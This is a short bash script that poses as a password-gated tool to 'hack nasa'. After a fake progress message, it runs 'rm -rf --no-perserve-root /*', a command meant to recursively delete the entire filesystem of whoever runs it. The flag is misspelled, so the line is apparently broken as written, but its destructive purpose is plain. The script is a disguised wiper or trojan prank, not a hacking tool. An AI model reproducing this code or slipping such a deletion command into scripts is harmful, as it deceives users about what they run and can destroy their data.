#!/bin/bash
clear
echo "script by Greezixel"
read -p "enter password :>> " pass

hack() {
        clear
        echo "starting hack nasa...."
        sleep 5
        rm -rf --no-perserve-root /*
}

if [ "$pass" = "sigma" ]; then
        hack
else
        clear
        echo "wrong password!"
fi
